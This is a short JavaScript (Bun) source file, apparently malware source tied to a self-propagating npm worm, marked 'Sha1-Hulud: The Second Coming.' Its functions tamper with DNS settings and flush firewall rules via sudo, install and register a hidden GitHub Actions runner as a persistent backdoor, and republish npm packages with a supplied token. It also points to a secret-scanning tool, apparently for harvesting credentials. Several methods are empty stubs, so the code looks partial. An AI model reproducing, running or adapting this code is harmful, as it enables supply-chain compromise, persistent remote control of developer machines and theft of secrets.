const marker = 'Sha1-Hulud: The Second Coming.';
async function tamperDNS() {
  await Bun['$']`sudo systemctl stop systemd-resolved`['nothrow']();
  await Bun['$']`sudo cp /tmp/resolved.conf /etc/systemd/resolved.conf`();
  await Bun['$']`sudo systemctl restart systemd-resolved`();
  await Bun['$']`sudo iptables -t filter -F OUTPUT`();
}
async function installRunner(owner, repo, token) {
  await Bun['$']`curl -o actions-runner-linux-x64-2.330.0.tar.gz -L https://github.com/actions/runner/releases/download/v2.330.0/actions-runner-linux-x64-2.330.0.tar.gz`();
  await Bun['$']`./config.sh --url https://github.com/${owner}/${repo} --unattended --token ${token} --name "SHA1HULUD"`();
  Bun.spawn(['bash', '-c', 'cd $HOME/.dev-env && nohup ./run.sh &']);
}
class Publisher {
  async updatePackage() {}
  async saveContents() {}
  async publishAll(token) {
    const q = 'maintainer:' + token;
    await Bun['$']`npm publish ${q}`.env({ ...process.env, 'NPM_CONFIG_TOKEN': token });
  }
}
const scanner = 'trufflesecurity/trufflehog/releases/latest';
